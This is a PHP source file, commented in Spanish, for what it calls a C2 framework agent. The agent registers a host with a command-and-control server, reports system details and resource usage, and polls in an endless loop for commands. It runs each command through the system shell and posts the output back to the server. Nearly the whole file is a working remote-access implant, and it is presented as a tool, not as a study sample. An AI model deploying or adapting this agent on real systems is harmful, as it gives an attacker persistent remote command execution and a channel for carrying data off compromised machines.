<?php
/**
 * C2 Framework - PHP Agent
 * Agente ligero que se conecta al servidor C2
 */

// ========================================
// CONFIGURACIÓN
// ========================================
define('C2_SERVER', 'http://localhost/c2-api');
define('AES_KEY', 'ba4gd0qnveoxHglI4OL8n0jRAteGLexoWN2FbOH2zsU=');
define('CHECK_INTERVAL', 5); // segundos
define('MAX_RETRIES', 999999); // intentos de reconexión

// ========================================
// INFORMACIÓN DEL SISTEMA
// ========================================
class SystemInfo {
    public static function getHostname() {
        return php_uname('n');
    }
    
    public static function getOS() {
        return PHP_OS;
    }
    
    public static function getIP() {
        // Intentar obtener IP real
        if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
            return $_SERVER['HTTP_CLIENT_IP'];
        } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
            return $_SERVER['HTTP_X_FORWARDED_FOR'];
        }
        
        // Obtener IP local
        $localIP = gethostbyname(gethostname());
        if ($localIP !== gethostname()) {
            return $localIP;
        }
        
        // Fallback
        return '127.0.0.1';
    }
    
    public static function getCPUUsage() {
        if (stristr(PHP_OS, 'win')) {
            // Windows
            $output = shell_exec('wmic cpu get loadpercentage');
            if ($output) {
                preg_match('/\d+/', $output, $matches);
                return isset($matches[0]) ? floatval($matches[0]) : 0;
            }
        } else {
            // Linux/Unix
            $load = sys_getloadavg();
            return $load ? round($load[0] * 10, 2) : 0;
        }
        return 0;
    }
    
    public static function getMemoryUsage() {
        if (stristr(PHP_OS, 'win')) {
            // Windows
            $output = shell_exec('wmic OS get FreePhysicalMemory,TotalVisibleMemorySize /Value');
            if ($output) {
                preg_match('/FreePhysicalMemory=(\d+)/', $output, $free);
                preg_match('/TotalVisibleMemorySize=(\d+)/', $output, $total);
                if (isset($free[1]) && isset($total[1])) {
                    $used = $total[1] - $free[1];
                    return round(($used / $total[1]) * 100, 2);
                }
            }
        } else {
            // Linux
            $meminfo = @file_get_contents('/proc/meminfo');
            if ($meminfo) {
                preg_match('/MemTotal:\s+(\d+)/', $meminfo, $total);
                preg_match('/MemAvailable:\s+(\d+)/', $meminfo, $available);
                if (isset($total[1]) && isset($available[1])) {
                    $used = $total[1] - $available[1];
                    return round(($used / $total[1]) * 100, 2);
                }
            }
        }
        return 0;
    }
    
    public static function getDiskUsage() {
        $total = disk_total_space('/');
        $free = disk_free_space('/');
        if ($total && $free) {
            return round((($total - $free) / $total) * 100, 2);
        }
        return 0;
    }
    
    public static function getProcessCount() {
        if (stristr(PHP_OS, 'win')) {
            $output = shell_exec('tasklist');
            return $output ? substr_count($output, "\n") : 0;
        } else {
            $output = shell_exec('ps aux');
            return $output ? substr_count($output, "\n") - 1 : 0;
        }
    }
}

// ========================================
// CLIENTE C2
// ========================================
class C2Agent {
    private $serverUrl;
    private $nodeId;
    private $token;
    private $retries = 0;
    
    public function __construct($serverUrl) {
        $this->serverUrl = $serverUrl;
    }
    
    public function register() {
        $data = [
            'hostname' => SystemInfo::getHostname(),
            'os' => SystemInfo::getOS(),
            'ip' => SystemInfo::getIP()
        ];
        
        $response = $this->apiCall('/nodes/register', 'POST', $data);
        
        if ($response && isset($response['id'])) {
            $this->nodeId = $response['id'];
            $this->token = $response['token'];
            $this->log("✅ Registrado exitosamente - ID: {$this->nodeId}");
            return true;
        }
        
        $this->log("❌ Error en el registro");
        return false;
    }
    
    public function run() {
        $this->log("🚀 Iniciando agente...");
        
        if (!$this->register()) {
            $this->log("❌ No se pudo registrar en el servidor");
            return;
        }
        
        $this->log("🔄 Entrando en bucle de polling...");
        
        while (true) {
            try {
                // Actualizar información del sistema
                $this->updateSystemInfo();
                
                // Verificar comandos pendientes
                $this->checkCommands();
                
                // Resetear contador de reintentos si todo va bien
                $this->retries = 0;
                
                sleep(CHECK_INTERVAL);
                
            } catch (Exception $e) {
                $this->retries++;
                $this->log("⚠️ Error: " . $e->getMessage());
                
                if ($this->retries > MAX_RETRIES) {
                    $this->log("❌ Máximo de reintentos alcanzado. Saliendo...");
                    break;
                }
                
                sleep(10); // Esperar más en caso de error
            }
        }
    }
    
    private function updateSystemInfo() {
        $data = [
            'node_id' => $this->nodeId,
            'cpu_usage' => SystemInfo::getCPUUsage(),
            'memory_usage' => SystemInfo::getMemoryUsage(),
            'disk_usage' => SystemInfo::getDiskUsage(),
            'processes' => SystemInfo::getProcessCount()
        ];
        
        $this->apiCall('/sysinfo', 'POST', $data, false);
    }
    
    private function checkCommands() {
        $response = $this->apiCall("/commands?node_id={$this->nodeId}", 'GET', null, false);
        
        if ($response && is_array($response)) {
            foreach ($response as $command) {
                if ($command['status'] === 'pending' && $command['node_id'] === $this->nodeId) {
                    $this->executeCommand($command['id'], $command['command']);
                }
            }
        }
    }
    
    private function executeCommand($commandId, $command) {
        $this->log("⚡ Ejecutando: $command");
        
        $startTime = microtime(true);
        
        // Ejecutar comando
        if (stristr(PHP_OS, 'win')) {
            // Windows: usar cmd
            $output = shell_exec("cmd /c $command 2>&1");
        } else {
            // Linux/Unix: usar bash
            $output = shell_exec("$command 2>&1");
        }
        
        $executionTime = microtime(true) - $startTime;
        
        $result = $output ?: 'Comando ejecutado sin salida';
        $status = 'executed';
        
        $this->log("✅ Resultado (" . round($executionTime, 3) . "s):\n" . substr($result, 0, 200));
        
        // Enviar resultado al servidor
        $this->sendCommandResult($commandId, $result, $status);
    }
    
    private function sendCommandResult($commandId, $result, $status) {
        $data = [
            'command_id' => $commandId,
            'result' => $result,
            'status' => $status
        ];
        
        $this->apiCall('/commands/result', 'POST', $data, false);
    }
    
    private function apiCall($endpoint, $method = 'GET', $data = null, $logErrors = true) {
        $url = $this->serverUrl . $endpoint;
        
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        
        if ($method === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
            curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        } elseif ($method === 'DELETE') {
            curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'DELETE');
        }
        
        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $error = curl_error($ch);
        curl_close($ch);
        
        if ($error && $logErrors) {
            throw new Exception("cURL Error: $error");
        }
        
        if ($httpCode >= 200 && $httpCode < 300) {
            return json_decode($response, true);
        }
        
        if ($logErrors && $httpCode !== 200) {
            $this->log("⚠️ HTTP $httpCode: $response");
        }
        
        return null;
    }
    
    private function log($message) {
        $timestamp = date('Y-m-d H:i:s');
        echo "[$timestamp] $message\n";
    }
}

// ========================================
// EJECUCIÓN
// ========================================
if (php_sapi_name() === 'cli') {
    echo "\n";
    echo "===========================================\n";
    echo "    C2 Framework - PHP Agent\n";
    echo "===========================================\n";
    echo "Servidor: " . C2_SERVER . "\n";
    echo "Hostname: " . SystemInfo::getHostname() . "\n";
    echo "OS: " . SystemInfo::getOS() . "\n";
    echo "IP: " . SystemInfo::getIP() . "\n";
    echo "===========================================\n";
    echo "\n";
    
    $agent = new C2Agent(C2_SERVER);
    $agent->run();
} else {
    echo "Este script debe ejecutarse desde la línea de comandos (CLI).\n";
    echo "Uso: php agent.php\n";
}
?>
